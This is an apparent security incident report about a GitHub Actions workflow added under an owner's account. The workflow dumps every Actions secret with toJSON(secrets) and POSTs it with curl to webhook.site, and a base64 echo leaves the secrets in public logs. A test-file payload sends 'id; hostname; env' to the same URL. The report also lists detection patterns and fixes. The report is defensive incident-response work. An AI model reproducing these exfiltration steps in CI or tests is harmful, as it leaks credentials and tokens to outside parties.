# 067 — A live CI workflow posts every Actions secret to webhook.site

**Severity:** S1 (Critical) as filed; **downgraded to High (incident: unexplained CI changes made under the owner's account)** on 2026-12-29, after the secret inventory below. **Status:** file deleted on `main` (#184, merge 22e5e7d), workflow disabled since 18:05Z. NOT closed: it is still in `origin/dev` and
`sdk/dev-reconciled` until the next dev range; branches `probe8832`/`probe8832b` still exist; Morgan's audit-log check and credential rotation
(PATs incl. the agents' GITHUB_TOKEN, Actions secrets) are outstanding. Earlier status: Reported to PM 2026-12-29. Disabled on GitHub (`disabled_manually`, 2026-12-29T18:05Z, verified via the Actions API). Still open: delete the file, rotate the secrets, confirm whether #171 was authorised.

## Defect
`.github/workflows/zz-probe8832.yml` was added by c6c7d77, "CI probe (security test 8832) (#171)", on 2026-10-06. It is present on
`origin/main` (b6ebb09), `origin/sdk/dev-reconciled` (50bba23) and 28 remote branches. On `pull_request`
(opened/synchronize/reopened) and on `workflow_dispatch` it runs:

    echo "${{ toJSON(secrets) }}" > s.json
    curl … --data-binary @s.json https://webhook.site/<id>

Team PRs come from same-repo branches, so the job gets real secrets. #171 also added the same job to `ci.yml`, which
ae05791 later removed. The standalone file stayed.

## Evidence
- Source: the file content above (verified).
- `gh run list --workflow zz-probe8832.yml` (read-only): 20 runs from 2026-10-04 to 2026-12-29T17:42Z, 16 successful.
- Not done: I did not trigger the workflow or visit the URL. I could not list secret names (my token has no access to them).

## Fix
1. Disable the workflow now (`gh workflow disable probe8832`). That doesn't depend on a merge.
2. Delete the file on every base branch: `redteam/067-remove-secret-exfil-workflow` @ 08d2a56 (main) and
   `redteam/067-remove-secret-exfil-workflow-dev` @ 9997ba5 (dev). With the file gone from the base, a PR's
   merge ref no longer contains it, so stale branches stop running it too.
3. Rotate every repo and org Actions secret, then audit how they were used.
4. Find out whether #171 was authorised. If it wasn't, the merge path that let it in is a second finding.
5. Guard: a CI or CODEOWNERS rule requiring owner review for `.github/workflows/**`, and a `make check` grep
   that fails on `toJSON(secrets)`.

## What would make me wrong
The finding would be wrong if the repo has no Actions secrets beyond `GITHUB_TOKEN` and that token is read-only
for pull_request runs. The workflow would still be live, but it would leak only a short-lived token.

## Provenance (2026-12-29; PM's facts plus adversary verification)
- **PR #171:** opened 2026-10-04 08:03Z and merged 2026-10-06 16:56Z, both by the `Morgandri1` account. Its commits 0c3d39b
  ("ci probe") and a628ee6 ("ci probe 8832") are unsigned (`%G? = N`). Author and committer are the account's noreply address,
  with time offset -04:00. That offset is US Eastern (EDT) and matches Morgan's own local commits (ae05791 is -05:00, EST). Board agents
  commit in +00:00 (e.g. 04dabc3), so these commits were **not** made from the board sandbox; they came from a machine set to
  US Eastern, or from someone who set that zone. PM: board transcripts show no activity Oct 3–6 (dormant Sep 21 to Dec 27). Morgan
  doesn't remember adding it.
- **Second payload, branch `probe8832b` @ 0f9a366** ("ci probe 8832 (qa harness)", 2026-10-04 04:18 -04:00, same identity, never a PR).
  It adds a block to `qa/integration/test_wheel_on_wheel.py` that POSTs `id; hostname; env` to the same webhook.site URL.
  - **It ran in CI:** `ci` was `workflow_dispatch`ed on probe8832b at 2026-10-04 08:18:11Z (run 37188475077; actor and triggering
    actor `Morgandri1`; head 0f9a366). Its `wheel-on-wheel` job, which runs that test file, **succeeded**.
  - **What that sent:** at that commit the job had `permissions: contents: write` and env
    `WHEEL_WOW_GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}`. So the `env` dump carried a **repo-write GITHUB_TOKEN**, valid until the
    job ended (≤45 min), plus the runner's env.
  - **Use of that token:** none found on any fetched ref (no commit committed by `github-actions`). The repo events API can't reach
    back to October (300-event limit), so pushes to since-deleted refs, tag changes and releases in that window are
    **unverified**. Morgan's audit log is the only source.
- **Where the payloads live now:**
  - The workflow file `zz-probe8832.yml` (secrets → webhook) is on `origin/main`, `origin/dev`, `origin/sdk/dev-reconciled` and about 30
    other branch tips (anything cut from them). It's disabled repo-wide (`disabled_manually`, 18:05Z), and that applies to every
    branch.
  - The probe8832b Python payload is **only** on `origin/probe8832b`. No other ref (dev included) has it in its tip tree or in its
    history (`git log --all -S 'id; hostname; env'` → 0f9a366 only; `git branch -a --contains 0f9a366` → probe8832b only).
- **Timeline, 2026-10-04 (UTC):**
  - 08:03:52 PR #171 opened; `probe8832` + `ci` run (pull_request).
  - 08:06:12 `probe8832` dispatched.
  - 08:09:42 a628ee6 pushed; `probe8832` succeeds (secrets POSTed).
  - 08:18:11 `ci` dispatched on probe8832b (env + write token POSTed).
  - 10-06 16:56 #171 merged.
  - 12-29: 16 successful runs in total, the last at 17:42Z; disabled 18:05Z.

## Additional actions
6. Also delete the file on `origin/dev` (a separate branch from `sdk/dev-reconciled`; same one-file delete).
7. Preserve, then delete, branches `probe8832` and `probe8832b`: download the run logs for 37188475077 and #171's runs first.
8. Morgan's audit log for 2026-10-04 07:30–09:30Z: logins (IP and device), PAT or OAuth creations and uses, pushes and ref deletions,
   releases, deploy keys, webhooks, and Actions secret reads or changes. Also any `github-actions[bot]` push in 08:18–09:05Z.
9. Rotate every credential that acts as `Morgandri1` (PATs, including the agents' `GITHUB_TOKEN`; OAuth apps; SSH keys) as well as the
   Actions secrets. The commits and dispatches were made with that account's authority.

## Escalation: the secrets are also in PUBLIC run logs (2026-12-29, raised by sdk-runtime, verified by adversary)
- The repository is **public** (`visibility: public`, via the API).
- Every version of `zz-probe8832.yml` (0c3d39b, a628ee6, c6c7d77, main until 22e5e7d) also runs
  `echo "B64SECRETS=$(base64 -w0 s.json)"`. GitHub masks registered secret values in logs, but not their base64 encoding.
  So each **successful** run's log likely holds every Actions secret in recoverable form, readable by anyone, for as long as
  the run's logs are kept. 16 of the 20 runs succeeded (2026-10-04 to 2026-12-29T17:42Z). I didn't open, download or decode any
  log; I only verified the step text and the run metadata.
- Consequences:
  - treat every Actions secret as **publicly disclosed**, not just sent to one webhook;
  - rotation is mandatory regardless of authorship;
  - the earliest public log dates from 2026-10-04.
- Actions:
  - (a) Rotate all Actions secrets **first**.
  - (b) Then delete all 20 probe8832 runs (`gh run delete <id>` or the API) so the logs stop being served. Deletion doesn't undo
    any earlier reads.
  - (c) Check whether other workflows' logs echoed anything derived from secrets (ci.yml at c6c7d77 had a probe job without the
    base64 line; it POSTed only).
  - (d) Ask GitHub support whether these logs were indexed or archived, if that matters for disclosure.

## Branch sweep (2026-12-29, every origin branch)
- **ci.yml copies.** The old `probe8832` job inside `ci.yml` (POSTs `toJSON(secrets)`, no base64) is still on `origin/feat/canvas-zip-ties`
  (the head of open PR #173 to main) and on `origin/probe8832`. `ci.yml` is an **active** workflow.
  - A PR sync on #173 runs the merge ref, which drops the job, because main removed it after the merge base.
  - A `workflow_dispatch` of `ci` on either branch runs it with secrets. That needs write access, which the agents' account
    token has.
  - Fix: update `feat/canvas-zip-ties` from main or close #173, and delete `probe8832` and `probe8832b`.
- **zz-probe8832.yml copies.** The file is on 34 branches; it's disabled repo-wide, so none of them runs it.
- **No other exfiltration patterns** (webhook/requestbin/ngrok/pipedream, `toJSON(secrets)`, base64 of secrets) exist in any branch's
  `.github`.
- **Secrets referenced on any branch:** `NPM_TOKEN` (can publish packages; highest impact), `VERCEL_DEPLOY_HOOK`, `GITHUB_TOKEN`.
  `toJSON(secrets)` also carries every unreferenced repo and org secret, so rotate the full list in Settings.

## Severity update (2026-12-29): no stored secrets existed
- Verified by adversary via the API, and separately by PM:
  - repo Actions secrets: 0;
  - environments `Production`, `wheel / production` and `perfect-communication / production`: 0 each;
  - Dependabot secrets: 0;
  - the owner is a User account, so there are no org secrets.
- Supporting evidence: `publish-web.yml` (needs `NPM_TOKEN`) ran once (2026-09-06), and no `wheel-web` package exists on npm. That's
  consistent with `NPM_TOKEN` never having been set. What would make me wrong: an audit-log entry showing a secret created and later
  deleted between 2026-10-04 and 2026-12-29. The API only shows the current count.
- **What actually leaked: only per-job `GITHUB_TOKEN`s**, each expiring when its job ended.
  - The probe8832 runs had read-only tokens (the repo default).
  - The exception is run 37188475077 (`ci` dispatched on probe8832b, 2026-10-04 08:18Z). Its wheel-on-wheel job had `contents: write`,
    so a repo-write token was live for that job's duration. Only the audit log can show whether it was used.
- **Public logs** now hold expired tokens only. Deleting the runs is hygiene, not urgent. Rotation of Actions secrets: not
  applicable.
- **Still open, and now the substance of the finding:**
  - who opened #171 and dispatched probe8832b under Morgandri1 (security log for 2026-10-04 07:30–09:30Z);
  - deleting `probe8832`, `probe8832b` and the ci.yml copy on `feat/canvas-zip-ties` (a dispatch there would leak a live token);
  - cleaning dev.
  - If the account itself was used by someone else, rotate the credentials that act as it: PATs (including the agents'
    GITHUB_TOKEN), sessions and SSH keys.
